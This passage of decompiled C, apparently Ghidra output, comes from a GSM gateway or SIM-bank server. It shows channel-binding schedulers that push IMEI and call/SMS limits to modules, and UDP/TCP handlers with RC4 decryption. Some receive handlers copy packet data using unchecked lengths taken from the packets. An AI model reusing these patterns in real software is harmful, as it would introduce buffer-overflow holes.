    local_28 = *(undefined4 *)(*(int *)(piVar2[0x18] + 0x98) + 0x28);
  }
  dlog(0,"scheduler_force2","scheduler.c",0x119,
       "cli%d limit_t=%d unit=%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
       ,piVar2[10],*(undefined4 *)(piVar2[0x18] + 0x7c),*(undefined4 *)(piVar2[0x18] + 0x80),
       local_30,local_2c,(int)*(char *)(piVar2[0x18] + 0x88),(int)*(char *)(piVar2[0x18] + 0x89),
       (int)*(char *)(piVar2[0x18] + 0x8a),(int)*(char *)(piVar2[0x18] + 0x8b));
  send_limit_time(piVar2,0x2d,*(undefined4 *)(piVar2[0x18] + 0x7c),
                  *(undefined4 *)(piVar2[0x18] + 0x80),local_30,local_2c,
                  (int)*(char *)(piVar2[0x18] + 0x88),(int)*(char *)(piVar2[0x18] + 0x89),
                  (int)*(char *)(piVar2[0x18] + 0x8a),(int)*(char *)(piVar2[0x18] + 0x8b),1);
  if (local_30 == -1) {
    local_8c = -1;
  }
  else {
    local_8c = local_30 / 0x3c;
  }
  if (*(int *)(piVar2[0x18] + 0x7c) == -1) {
    local_88 = -1;
  }
  else {
    local_88 = *(int *)(piVar2[0x18] + 0x7c) / 0x3c;
  }
  send_dev_called_time
            (*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(piVar2[0x18] + 0x28),local_88,local_8c,
             local_2c,0,0,0);
  send_limit_sms(piVar2,0x2e,*(undefined4 *)(piVar2[0x18] + 0x84),local_28,1);
  send_dev_sms_limit(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(piVar2[0x18] + 0x28),
                     *(undefined4 *)(piVar2[0x18] + 0x84),local_28);
  send_dev_state(*(undefined4 *)(param_1 + 0x14),piVar4[10],*(undefined1 *)((int)piVar4 + 0x32),0x14
                );
  send_dev_state(*(undefined4 *)(param_1 + 0x14),piVar4[10],*(undefined1 *)((int)piVar4 + 0x32),0x1e
                );
  if (local_scheduler != 0) {
    set_module_state(*(undefined4 *)(piVar4[0x18] + 0x28),&DAT_0806a6a8);
  }
  if (((char)piVar4[0x29] == '\x02') && (*(int *)(piVar4[0x18] + 0x58) != 0)) {
    dlog(0,"scheduler_force2","scheduler.c",0x119,"cli%d imei=%s",piVar4[10],
         *(undefined4 *)(piVar4[0x18] + 0x58));
    uVar5 = 0xffffffff;
    pcVar6 = *(char **)(piVar4[0x18] + 0x58);
    do {
      if (uVar5 == 0) break;
      uVar5 = uVar5 - 1;
      cVar1 = *pcVar6;
      pcVar6 = pcVar6 + 1;
    } while (cVar1 != '\0');
    send_ctl_msg(piVar4,0x2b,*(undefined4 *)(piVar4[0x18] + 0x58),~uVar5 - 1,1);
    *(undefined1 *)((int)piVar4 + 0xb1) = 5;
  }
  else if ((char)piVar4[0x29] == '\x01') {
    send_ctl_msg(piVar4,0x2a,0,0,1);
  }
  else if ((char)piVar4[0x29] == '\x03') {
    if (*(int *)(piVar4[0x18] + 0x58) == 0) {
      if (*(int *)(piVar4[0x18] + 0x58) == 0) {
        send_ctl_msg(piVar4,0x2a,0,0,1);
      }
    }
    else {
      uVar5 = 0xffffffff;
      pcVar6 = *(char **)(piVar4[0x18] + 0x58);
      do {
        if (uVar5 == 0) break;
        uVar5 = uVar5 - 1;
        cVar1 = *pcVar6;
        pcVar6 = pcVar6 + 1;
      } while (cVar1 != '\0');
      send_ctl_msg(piVar4,0x2b,*(undefined4 *)(piVar4[0x18] + 0x58),~uVar5 - 1,1);
    }
  }
  send_ctl_msg(piVar4,0x28,0,0,1);
  local_20 = -1;
  local_1c = 0xffffffff;
  local_18 = 0xffffffff;
  if (*(int *)(piVar4[0x18] + 0x98) != 0) {
    local_20 = *(int *)(*(int *)(piVar4[0x18] + 0x98) + 0x1c);
    local_1c = *(undefined4 *)(*(int *)(piVar4[0x18] + 0x98) + 0x20);
    local_18 = *(undefined4 *)(*(int *)(piVar4[0x18] + 0x98) + 0x28);
  }
  dlog(0,"scheduler_force2","scheduler.c",0x119,
       "cli%d limit_t=%d unit=%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
       ,piVar4[10],*(undefined4 *)(piVar4[0x18] + 0x7c),*(undefined4 *)(piVar4[0x18] + 0x80),
       local_20,local_1c,(int)*(char *)(piVar4[0x18] + 0x88),(int)*(char *)(piVar4[0x18] + 0x89),
       (int)*(char *)(piVar4[0x18] + 0x8a),(int)*(char *)(piVar4[0x18] + 0x8b));
  send_limit_time(piVar4,0x2d,*(undefined4 *)(piVar4[0x18] + 0x7c),
                  *(undefined4 *)(piVar4[0x18] + 0x80),local_20,local_1c,
                  (int)*(char *)(piVar4[0x18] + 0x88),(int)*(char *)(piVar4[0x18] + 0x89),
                  (int)*(char *)(piVar4[0x18] + 0x8a),(int)*(char *)(piVar4[0x18] + 0x8b),1);
  if (local_20 == -1) {
    local_78 = -1;
  }
  else {
    local_78 = local_20 / 0x3c;
  }
  if (*(int *)(piVar4[0x18] + 0x7c) == -1) {
    local_74 = -1;
  }
  else {
    local_74 = *(int *)(piVar4[0x18] + 0x7c) / 0x3c;
  }
  send_dev_called_time
            (*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(piVar4[0x18] + 0x28),local_74,local_78,
             local_1c,0,0,0);
  send_limit_sms(piVar4,0x2e,*(undefined4 *)(piVar4[0x18] + 0x84),local_18,1);
  send_dev_sms_limit(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(piVar4[0x18] + 0x28),
                     *(undefined4 *)(piVar4[0x18] + 0x84),local_18);
LAB_080565fe:
  local_64 = datalist_next(local_64);
  goto LAB_0805660c;
}



/* FUNCTION scheduler_polling @ 0805662c */

void scheduler_polling(int param_1)

{
  stop_timer(*(undefined4 *)(param_1 + 0x18));
  _scheduler(param_1);
  start_timer(*(undefined4 *)(param_1 + 0x18),0xffffffff);
  dump_idle_cli(param_1);
  return;
}



/* FUNCTION dump_idle_cli @ 0805666e */

void dump_idle_cli(void)

{
  return;
}



/* FUNCTION scheduler_fixed @ 08056676 */

void scheduler_fixed(int param_1)

{
  char cVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  char *pcVar5;
  int local_48;
  int local_44;
  int local_34;
  int local_30;
  int local_20;
  undefined4 local_1c;
  undefined4 local_18;
  
  local_34 = datalist_first(*(undefined4 *)(param_1 + 8));
  do {
    if (local_34 == 0) {
      return;
    }
    iVar2 = datalist_itdata(local_34);
    iVar3 = get_group_by_id(*(undefined2 *)(iVar2 + 0x2c));
    if ((local_scheduler != 0) || (*(char *)(iVar3 + 0x1d) != '\0')) {
      for (local_30 = datalist_first(*(undefined4 *)(param_1 + 4)); local_30 != 0;
          local_30 = datalist_next(local_30)) {
        iVar3 = datalist_itdata(local_30);
        if ((((*(int *)(iVar2 + 0x60) == 0) && (*(char *)(iVar3 + 0x90) != '\0')) &&
            (*(int *)(iVar3 + 0x7c) != 0)) &&
           ((*(int *)(iVar3 + 0x84) != 0 && (*(short *)(iVar3 + 0x30) == *(short *)(iVar2 + 0x30))))
           ) {
          *(int *)(iVar3 + 0x60) = iVar2;
          *(int *)(iVar2 + 0x60) = iVar3;
          *(undefined1 *)(iVar2 + 0xa4) = *(undefined1 *)(iVar3 + 0xa4);
          send_binding_state2(iVar2,1);
          send_sys_state(*(undefined4 *)(param_1 + 0x14),*(undefined2 *)(iVar3 + 0x2c),
                         *(undefined4 *)(iVar3 + 0x28),*(undefined4 *)(iVar2 + 0x28),"channel bind")
          ;
          send_binding_state2(iVar2,1);
          send_dev_state(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(iVar2 + 0x28),
                         *(undefined1 *)(iVar2 + 0x32),0x14);
          send_dev_state(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(iVar2 + 0x28),
                         *(undefined1 *)(iVar2 + 0x32),0x1e);
          if (local_scheduler != 0) {
            set_module_state(*(undefined4 *)(iVar3 + 0x28),&DAT_0806a6a8);
            set_binding_info(*(undefined4 *)(iVar3 + 0x28),*(undefined4 *)(iVar2 + 0x28));
          }
          if ((*(char *)(iVar2 + 0xa4) == '\x02') && (*(int *)(*(int *)(iVar2 + 0x60) + 0x58) != 0))
          {
            dlog(0,"scheduler_fixed","scheduler.c",0x15f,"cli%d imei=%s",
                 *(undefined4 *)(iVar2 + 0x28),*(undefined4 *)(*(int *)(iVar2 + 0x60) + 0x58));
            uVar4 = 0xffffffff;
            pcVar5 = *(char **)(*(int *)(iVar2 + 0x60) + 0x58);
            do {
              if (uVar4 == 0) break;
              uVar4 = uVar4 - 1;
              cVar1 = *pcVar5;
              pcVar5 = pcVar5 + 1;
            } while (cVar1 != '\0');
            send_ctl_msg(iVar2,0x2b,*(undefined4 *)(*(int *)(iVar2 + 0x60) + 0x58),~uVar4 - 1,1);
            *(undefined1 *)(iVar2 + 0xb1) = 5;
          }
          else if (*(char *)(iVar2 + 0xa4) == '\x01') {
            send_ctl_msg(iVar2,0x2a,0,0,1);
          }
          else if (*(char *)(iVar2 + 0xa4) == '\x03') {
            if (*(int *)(*(int *)(iVar2 + 0x60) + 0x58) == 0) {
              if (*(int *)(*(int *)(iVar2 + 0x60) + 0x58) == 0) {
                send_ctl_msg(iVar2,0x2a,0,0,1);
              }
            }
            else {
              uVar4 = 0xffffffff;
              pcVar5 = *(char **)(*(int *)(iVar2 + 0x60) + 0x58);
              do {
                if (uVar4 == 0) break;
                uVar4 = uVar4 - 1;
                cVar1 = *pcVar5;
                pcVar5 = pcVar5 + 1;
              } while (cVar1 != '\0');
              send_ctl_msg(iVar2,0x2b,*(undefined4 *)(*(int *)(iVar2 + 0x60) + 0x58),~uVar4 - 1,1);
            }
          }
          send_ctl_msg(iVar2,0x28,0,0,1);
          local_20 = -1;
          local_1c = 0xffffffff;
          local_18 = 0xffffffff;
          if (*(int *)(*(int *)(iVar2 + 0x60) + 0x98) != 0) {
            local_20 = *(int *)(*(int *)(*(int *)(iVar2 + 0x60) + 0x98) + 0x1c);
            local_1c = *(undefined4 *)(*(int *)(*(int *)(iVar2 + 0x60) + 0x98) + 0x20);
            local_18 = *(undefined4 *)(*(int *)(*(int *)(iVar2 + 0x60) + 0x98) + 0x28);
          }
          dlog(0,"scheduler_fixed","scheduler.c",0x161,
               "cli%d limit_t=%d unit=%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
               ,*(undefined4 *)(iVar2 + 0x28),*(undefined4 *)(*(int *)(iVar2 + 0x60) + 0x7c),
               *(undefined4 *)(*(int *)(iVar2 + 0x60) + 0x80),local_20,local_1c,
               (int)*(char *)(*(int *)(iVar2 + 0x60) + 0x88),
               (int)*(char *)(*(int *)(iVar2 + 0x60) + 0x89),
               (int)*(char *)(*(int *)(iVar2 + 0x60) + 0x8a),
               (int)*(char *)(*(int *)(iVar2 + 0x60) + 0x8b));
          send_limit_time(iVar2,0x2d,*(undefined4 *)(*(int *)(iVar2 + 0x60) + 0x7c),
                          *(undefined4 *)(*(int *)(iVar2 + 0x60) + 0x80),local_20,local_1c,
                          (int)*(char *)(*(int *)(iVar2 + 0x60) + 0x88),
                          (int)*(char *)(*(int *)(iVar2 + 0x60) + 0x89),
                          (int)*(char *)(*(int *)(iVar2 + 0x60) + 0x8a),
                          (int)*(char *)(*(int *)(iVar2 + 0x60) + 0x8b),1);
          local_44 = *(int *)(*(int *)(iVar2 + 0x60) + 0x7c);
          if (local_20 == -1) {
            local_48 = -1;
          }
          else {
            local_48 = local_20 / 0x3c;
          }
          if (local_44 == -1) {
            local_44 = -1;
          }
          else {
            local_44 = local_44 / 0x3c;
          }
          send_dev_called_time
                    (*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(*(int *)(iVar2 + 0x60) + 0x28),
                     local_44,local_48,local_1c,0,0,0);
          send_limit_sms(iVar2,0x2e,*(undefined4 *)(*(int *)(iVar2 + 0x60) + 0x84),local_18,1);
          send_dev_sms_limit(*(undefined4 *)(param_1 + 0x14),
                             *(undefined4 *)(*(int *)(iVar2 + 0x60) + 0x28),
                             *(undefined4 *)(*(int *)(iVar2 + 0x60) + 0x84),local_18);
        }
      }
    }
    local_34 = datalist_next(local_34);
  } while( true );
}



/* FUNCTION scheduler_fixed2 @ 08056d4f */

void scheduler_fixed2(int param_1)

{
  char cVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  char *pcVar5;
  int local_38;
  int local_34;
  int local_30;
  int local_2c;
  int local_20;
  undefined4 local_1c;
  undefined4 local_18;
  
  local_30 = datalist_first(*(undefined4 *)(param_1 + 4));
  do {
    if (local_30 == 0) {
      return;
    }
    iVar2 = datalist_itdata(local_30);
    if ((*(int *)(iVar2 + 0x34) != 0) && (*(int *)(iVar2 + 0x60) == 0)) {
      for (local_2c = datalist_first(*(undefined4 *)(param_1 + 8)); local_2c != 0;
          local_2c = datalist_next(local_2c)) {
        iVar3 = datalist_itdata(local_2c);
        if ((((*(int *)(iVar2 + 0x34) == *(int *)(iVar3 + 0x28)) &&
             (*(char *)(iVar2 + 0x90) != '\0')) && (*(int *)(iVar2 + 0x7c) != 0)) &&
           ((*(int *)(iVar2 + 0x84) != 0 && (*(char *)(iVar3 + 0xb2) == '\0')))) {
          *(int *)(iVar2 + 0x60) = iVar3;
          *(int *)(iVar3 + 0x60) = iVar2;
          *(undefined1 *)(iVar3 + 0xa4) = *(undefined1 *)(iVar2 + 0xa4);
          send_binding_state2(iVar3,1);
          send_sys_state(*(undefined4 *)(param_1 + 0x14),*(undefined2 *)(iVar2 + 0x2c),
                         *(undefined4 *)(iVar2 + 0x28),*(undefined4 *)(iVar3 + 0x28),"channel bind")
          ;
          send_dev_state(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(iVar3 + 0x28),
                         *(undefined1 *)(iVar3 + 0x32),0x14);
          send_dev_state(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(iVar3 + 0x28),
                         *(undefined1 *)(iVar3 + 0x32),0x1e);
          if ((*(char *)(iVar3 + 0xa4) == '\x02') && (*(int *)(*(int *)(iVar3 + 0x60) + 0x58) != 0))
          {
            dlog(0,"scheduler_fixed2","scheduler.c",0x17a,"cli%d imei=%s",
                 *(undefined4 *)(iVar3 + 0x28),*(undefined4 *)(*(int *)(iVar3 + 0x60) + 0x58));
            uVar4 = 0xffffffff;
            pcVar5 = *(char **)(*(int *)(iVar3 + 0x60) + 0x58);
            do {
              if (uVar4 == 0) break;
              uVar4 = uVar4 - 1;
              cVar1 = *pcVar5;
              pcVar5 = pcVar5 + 1;
            } while (cVar1 != '\0');
            send_ctl_msg(iVar3,0x2b,*(undefined4 *)(*(int *)(iVar3 + 0x60) + 0x58),~uVar4 - 1,1);
            *(undefined1 *)(iVar3 + 0xb1) = 5;
          }
          else if (*(char *)(iVar3 + 0xa4) == '\x01') {
            send_ctl_msg(iVar3,0x2a,0,0,1);
          }
          else if (*(char *)(iVar3 + 0xa4) == '\x03') {
            if (*(int *)(*(int *)(iVar3 + 0x60) + 0x58) == 0) {
              if (*(int *)(*(int *)(iVar3 + 0x60) + 0x58) == 0) {
                send_ctl_msg(iVar3,0x2a,0,0,1);
              }
            }
            else {
              uVar4 = 0xffffffff;
              pcVar5 = *(char **)(*(int *)(iVar3 + 0x60) + 0x58);
              do {
                if (uVar4 == 0) break;
                uVar4 = uVar4 - 1;
                cVar1 = *pcVar5;
                pcVar5 = pcVar5 + 1;
              } while (cVar1 != '\0');
              send_ctl_msg(iVar3,0x2b,*(undefined4 *)(*(int *)(iVar3 + 0x60) + 0x58),~uVar4 - 1,1);
            }
          }
          send_ctl_msg(iVar3,0x28,0,0,1);
          local_20 = -1;
          local_1c = 0xffffffff;
          local_18 = 0xffffffff;
          if (*(int *)(*(int *)(iVar3 + 0x60) + 0x98) != 0) {
            local_20 = *(int *)(*(int *)(*(int *)(iVar3 + 0x60) + 0x98) + 0x1c);
            local_1c = *(undefined4 *)(*(int *)(*(int *)(iVar3 + 0x60) + 0x98) + 0x20);
            local_18 = *(undefined4 *)(*(int *)(*(int *)(iVar3 + 0x60) + 0x98) + 0x28);
          }
          dlog(0,"scheduler_fixed2","scheduler.c",0x17c,
               "cli%d limit_t=%d unit=%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
               ,*(undefined4 *)(iVar3 + 0x28),*(undefined4 *)(*(int *)(iVar3 + 0x60) + 0x7c),
               *(undefined4 *)(*(int *)(iVar3 + 0x60) + 0x80),local_20,local_1c,
               (int)*(char *)(*(int *)(iVar3 + 0x60) + 0x88),
               (int)*(char *)(*(int *)(iVar3 + 0x60) + 0x89),
               (int)*(char *)(*(int *)(iVar3 + 0x60) + 0x8a),
               (int)*(char *)(*(int *)(iVar3 + 0x60) + 0x8b));
          send_limit_time(iVar3,0x2d,*(undefined4 *)(*(int *)(iVar3 + 0x60) + 0x7c),
                          *(undefined4 *)(*(int *)(iVar3 + 0x60) + 0x80),local_20,local_1c,
                          (int)*(char *)(*(int *)(iVar3 + 0x60) + 0x88),
                          (int)*(char *)(*(int *)(iVar3 + 0x60) + 0x89),
                          (int)*(char *)(*(int *)(iVar3 + 0x60) + 0x8a),
                          (int)*(char *)(*(int *)(iVar3 + 0x60) + 0x8b),1);
          local_34 = *(int *)(*(int *)(iVar3 + 0x60) + 0x7c);
          if (local_20 == -1) {
            local_38 = -1;
          }
          else {
            local_38 = local_20 / 0x3c;
          }
          if (local_34 == -1) {
            local_34 = -1;
          }
          else {
            local_34 = local_34 / 0x3c;
          }
          send_dev_called_time
                    (*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(*(int *)(iVar3 + 0x60) + 0x28),
                     local_34,local_38,local_1c,0,0,0);
          send_limit_sms(iVar3,0x2e,*(undefined4 *)(*(int *)(iVar3 + 0x60) + 0x84),local_18,1);
          send_dev_sms_limit(*(undefined4 *)(param_1 + 0x14),
                             *(undefined4 *)(*(int *)(iVar3 + 0x60) + 0x28),
                             *(undefined4 *)(*(int *)(iVar3 + 0x60) + 0x84),local_18);
        }
      }
    }
    local_30 = datalist_next(local_30);
  } while( true );
}



/* FUNCTION resend_msg @ 080573c8 */

void resend_msg(int *param_1)

{
  int iVar1;
  int iVar2;
  ssize_t sVar3;
  
  iVar1 = *param_1;
  iVar2 = param_1[1];
  stop_timer(param_1[10]);
  sVar3 = sendto(param_1[4],(void *)param_1[2],param_1[3],0x40,(sockaddr *)(param_1 + 5),param_1[9])
  ;
  if (sVar3 < 0) {
    dlog(0,"resend_msg","svr.c",0x65,"resend_msg(): %m");
    *(int *)(iVar1 + 0x20) = *(int *)(iVar1 + 0x20) + -1;
    if (*(int *)(iVar1 + 0x20) < 1) {
      reopen_sock(iVar1,iVar2);
      if (param_1[2] != 0) {
        free((void *)param_1[2]);
      }
      destroy_timer(param_1[10]);
      free(param_1);
      return;
    }
  }
  else {
    *(undefined4 *)(iVar1 + 0x20) = 0x32;
  }
  param_1[0xb] = param_1[0xb] + -1;
  if (param_1[0xb] < 1) {
    if (param_1[2] != 0) {
      free((void *)param_1[2]);
    }
    destroy_timer(param_1[10]);
    free(param_1);
  }
  else {
    start_timer(param_1[10],0xffffffff);
  }
  return;
}



/* FUNCTION rsmsg_create @ 08057536 */

undefined4 *
rsmsg_create(undefined4 param_1,int param_2,undefined1 *param_3,size_t param_4,undefined4 param_5)

{
  void *pvVar1;
  undefined4 uVar2;
  int iVar3;
  undefined1 *puVar4;
  undefined4 *puVar5;
  undefined4 *local_20;
  
  local_20 = malloc(0x30);
  if (local_20 == (undefined4 *)0x0) {
    logsyserr(0,"rsmsg_create","svr.c",0x81);
    local_20 = (undefined4 *)0x0;
  }
  else {
    puVar5 = local_20;
    for (iVar3 = 0xc; iVar3 != 0; iVar3 = iVar3 + -1) {
      *puVar5 = 0;
      puVar5 = puVar5 + 1;
    }
    *local_20 = param_1;
    local_20[1] = param_2;
    local_20[0xb] = param_5;
    local_20[5] = 0;
    local_20[6] = 0;
    local_20[7] = 0;
    local_20[8] = 0;
    puVar4 = (undefined1 *)(param_2 + 0x40);
    puVar5 = local_20 + 5;
    for (iVar3 = *(int *)(param_2 + 0x50); iVar3 != 0; iVar3 = iVar3 + -1) {
      *(undefined1 *)puVar5 = *puVar4;
      puVar4 = puVar4 + 1;
      puVar5 = (undefined4 *)((int)puVar5 + 1);
    }
    local_20[9] = *(undefined4 *)(param_2 + 0x50);
    local_20[4] = *(undefined4 *)(param_2 + 0x3c);
    local_20[3] = param_4;
    pvVar1 = malloc(param_4);
    local_20[2] = pvVar1;
    if (local_20[2] == 0) {
      logsyserr(0,"rsmsg_create","svr.c",0x91);
      free(local_20);
      local_20 = (undefined4 *)0x0;
    }
    else {
      puVar4 = (undefined1 *)local_20[2];
      for (; param_4 != 0; param_4 = param_4 - 1) {
        *puVar4 = *param_3;
        param_3 = param_3 + 1;
        puVar4 = puVar4 + 1;
      }
      uVar2 = _create_timer(0x14,local_20,resend_msg,"resend_msg");
      local_20[10] = uVar2;
      start_timer(local_20[10],0xffffffff);
    }
  }
  return local_20;
}



/* FUNCTION svr_callback @ 080576c7 */

void svr_callback(undefined4 param_1,uint param_2,int param_3)

{
  bool bVar1;
  int *piVar2;
  undefined1 local_420 [1024];
  sockaddr local_20;
  socklen_t local_10;
  int local_c;
  ssize_t local_8;
  
  if ((param_2 & 1) != 0) {
    local_c = 0;
    memset(local_420,0,0x400);
    local_20.sa_family = 0;
    local_20.sa_data[0] = '\0';
    local_20.sa_data[1] = '\0';
    local_20.sa_data[2] = '\0';
    local_20.sa_data[3] = '\0';
    local_20.sa_data[4] = '\0';
    local_20.sa_data[5] = '\0';
    local_20.sa_data[6] = '\0';
    local_20.sa_data[7] = '\0';
    local_20.sa_data[8] = '\0';
    local_20.sa_data[9] = '\0';
    local_20.sa_data[10] = '\0';
    local_20.sa_data[0xb] = '\0';
    local_20.sa_data[0xc] = '\0';
    local_20.sa_data[0xd] = '\0';
    local_10 = 0x10;
    do {
      local_8 = recvfrom(param_3,local_420,0x400,0,&local_20,&local_10);
      if (-1 < local_8) {
        handle_net_msg(param_1,local_420,local_8,&local_20,local_10,0,param_3,0);
        return;
      }
      piVar2 = __errno_location();
    } while ((*piVar2 == 0xb) && (bVar1 = local_c < 5, local_c = local_c + 1, bVar1));
    logsyserr(0,"svr_callback","svr.c",0xac);
  }
  return;
}



/* FUNCTION svr_callback_rc4 @ 080577eb */

void svr_callback_rc4(int param_1,uint param_2,int param_3)

{
  bool bVar1;
  int *piVar2;
  undefined1 local_420 [1024];
  sockaddr local_20;
  socklen_t local_10;
  int local_c;
  ssize_t local_8;
  
  if ((param_2 & 1) != 0) {
    local_c = 0;
    memset(local_420,0,0x400);
    local_20.sa_family = 0;
    local_20.sa_data[0] = '\0';
    local_20.sa_data[1] = '\0';
    local_20.sa_data[2] = '\0';
    local_20.sa_data[3] = '\0';
    local_20.sa_data[4] = '\0';
    local_20.sa_data[5] = '\0';
    local_20.sa_data[6] = '\0';
    local_20.sa_data[7] = '\0';
    local_20.sa_data[8] = '\0';
    local_20.sa_data[9] = '\0';
    local_20.sa_data[10] = '\0';
    local_20.sa_data[0xb] = '\0';
    local_20.sa_data[0xc] = '\0';
    local_20.sa_data[0xd] = '\0';
    local_10 = 0x10;
    do {
      local_8 = recvfrom(param_3,local_420,0x400,0,&local_20,&local_10);
      if (-1 < local_8) {
        if (*(int *)(param_1 + 0x28) != 0) {
          rc4_crypt(local_420,local_8,*(undefined4 *)(param_1 + 0x28));
        }
        handle_net_msg(param_1,local_420,local_8,&local_20,local_10,0,param_3,1);
        return;
      }
      piVar2 = __errno_location();
    } while ((*piVar2 == 0xb) && (bVar1 = local_c < 5, local_c = local_c + 1, bVar1));
    logsyserr(0,"svr_callback_rc4","svr.c",0xc3);
  }
  return;
}



/* FUNCTION svr_tcp_callback @ 08057938 */

void svr_tcp_callback(undefined4 param_1,uint param_2,int param_3)

{
  int iVar1;
  char *pcVar2;
  char *pcVar3;
  char local_834 [1024];
  char local_434 [1024];
  undefined4 local_34;
  undefined4 local_2d;
  undefined1 local_29;
  ssize_t local_28;
  int local_24;
  int local_20;
  int local_1c;
  char *local_18;
  char *local_14;
  ushort local_e;
  
  if ((param_2 & 1) != 0) {
    local_24 = 0;
    local_20 = 0;
    local_2d = 0;
    local_29 = 0;
    local_18 = local_434;
    local_34 = 0x43215678;
    memset(local_434,0,0x400);
    local_28 = recv(param_3,local_434,0x400,0);
    if (local_28 < 1) {
      logsyserr(0,"svr_tcp_callback","svr.c",0xd6);
      machine_release(param_1,param_3);
      unregister_sock(param_3,param_1,svr_tcp_callback);
      close(param_3);
    }
    else {
      local_2d = local_34;
      while (10 < local_28) {
        local_14 = local_18 + 10;
        local_20 = 0;
        local_1c = 0;
        while( true ) {
          if (local_28 <= local_1c) goto LAB_08057c55;
          iVar1 = strncmp(local_14,(char *)&local_2d,4);
          if ((iVar1 == 0) &&
             ((((((((local_e = (ushort)(byte)local_14[8], local_e == 0 || (local_e == 1)) ||
                   (local_e == 0x65)) ||
                  (((local_e == 3 || (local_e == 10)) ||
                   ((local_e == 0xb || ((local_e == 0x14 || (local_e == 0x15)))))))) ||
                 (local_e == 0x1e)) ||
                ((((((local_e == 0x1f || (local_e == 0x28)) || (local_e == 0x29)) ||
                   ((local_e == 0x2a || (local_e == 0x2b)))) || (local_e == 0x2d)) ||
                 (((local_e == 0x3c || (local_e == 0x3d)) ||
                  (((local_e == 0x46 ||
                    (((local_e == 0x47 || (local_e == 0x48)) || (local_e == 0x49)))) ||
                   (((local_e == 0x4a || (local_e == 0x50)) || (local_e == 0x5a)))))))))) ||
               (((local_e == 100 || (local_e == 200)) ||
                ((local_e == 0xc9 || (((local_e == 0x5d || (local_e == 0xca)) || (local_e == 0x4b)))
                 ))))) || ((local_e == 0x4c || (local_e == 0x4d)))))) break;
          local_1c = local_1c + 1;
          local_14 = local_14 + 1;
        }
        memset(local_834,0,0x400);
        iVar1 = (int)local_14 - (int)local_18;
        pcVar2 = local_18;
        pcVar3 = local_834;
        local_24 = iVar1;
        for (; iVar1 != 0; iVar1 = iVar1 + -1) {
          *pcVar3 = *pcVar2;
          pcVar2 = pcVar2 + 1;
          pcVar3 = pcVar3 + 1;
        }
        local_20 = 1;
        handle_net_msg(param_1,local_834,local_24,0,0,1,param_3,0);
        local_18 = local_14;
        local_28 = local_28 - local_24;
LAB_08057c55:
        if (local_20 == 0) {
          handle_net_msg(param_1,local_18,local_28,0,0,1,param_3,0);
          return;
        }
      }
    }
  }
  return;
}



/* FUNCTION svr_tcp_callback_rc4 @ 08057cb1 */

void svr_tcp_callback_rc4(int param_1,uint param_2,int param_3)

{
  ssize_t sVar1;
  undefined1 *puVar2;
  int *piVar3;
  undefined4 local_820;
  int local_81c;
  int local_818;
  undefined1 local_814 [1016];
  undefined1 local_41c [1024];
  ssize_t local_1c;
  int local_18;
  int local_14;
  int local_10;
  
  if ((param_2 & 1) != 0) {
    local_18 = 0;
    local_14 = 0x43215678;
    local_10 = 0;
    memset(local_41c,0,0x400);
    local_1c = recv(param_3,local_41c,0x400,0);
    if (local_1c < 1) {
      logsyserr(0,"svr_tcp_callback_rc4","svr.c",0x107);
      machine_release(param_1,param_3);
      unregister_sock(param_3,param_1,svr_tcp_callback_rc4);
      close(param_3);
    }
    else {
      for (; 0 < local_1c; local_1c = local_1c - local_18) {
        puVar2 = local_41c + local_10;
        piVar3 = &local_81c;
        for (sVar1 = local_1c; sVar1 != 0; sVar1 = sVar1 + -1) {
          *(undefined1 *)piVar3 = *puVar2;
          puVar2 = puVar2 + 1;
          piVar3 = (int *)((int)piVar3 + 1);
        }
        rc4_crypt(&local_81c,local_1c,*(undefined4 *)(param_1 + 0x28));
        local_14 = local_81c;
        if (local_81c != 0x43215678) {
          return;
        }
        local_18 = local_818;
        if (local_1c < local_818) {
          return;
        }
        memmove(&local_818,local_814,local_818 - 8);
        local_814[local_18 + -0xc] = 0;
        local_820 = 1;
        handle_net_msg(param_1,&local_81c,local_18 + -4,0,0,1,param_3);
        local_10 = local_10 + local_18;
      }
    }
  }
  return;
}



/* FUNCTION handle_net_msg @ 08057e9e */

void handle_net_msg(undefined4 param_1,int *param_2,undefined4 param_3,undefined4 param_4,
                   undefined4 param_5,int param_6,int param_7,int param_8)

{
  char cVar1;
  char cVar2;
  int iVar3;
  int iVar4;
  code *local_28;
  
  if (*param_2 == 0x43215678) {
    iVar3 = param_2[1];
    cVar1 = (char)param_2[2];
    cVar2 = *(char *)((int)param_2 + 10);
    iVar4 = param_2[3];
    if (cVar1 == '\0') {
      handle_msg(param_1,iVar3,cVar2,param_2,param_3,iVar4);
    }
    else if ((cVar1 == '\x01') || (cVar1 == '\x03')) {
      handle_keep_alive(param_1,iVar3,cVar1,cVar2,param_2,param_3,param_4,param_5,param_6,param_7,
                        param_8);
    }
    else if (cVar1 == 'e') {
      handle_keep_alive_no_binding
                (param_1,iVar3,0x65,cVar2,param_2,param_3,param_4,param_5,param_6,param_7,param_8);
    }
    else if ((cVar2 == '\x02') && ((cVar1 == '\x14' || (cVar1 == '\x15')))) {
      handle_module_call_state(param_1,cVar1,iVar3,param_2,param_3);
    }
    else if ((cVar2 == '\x02') && ((cVar1 == '\x1f' || (cVar1 == '\x1e')))) {
      handle_module_login_state(param_1,cVar1,iVar3,param_2,param_3);
    }
    else if ((cVar2 == '\x02') && (cVar1 == 'P')) {
      handle_limit_time_query(param_1,iVar3,param_2);
    }
    else if ((cVar2 == '\x02') && (cVar1 == 'F')) {
      handle_module_call_limit(param_1,iVar3,param_2,param_3);
    }
    else if ((cVar2 == '\x02') && (cVar1 == 'K')) {
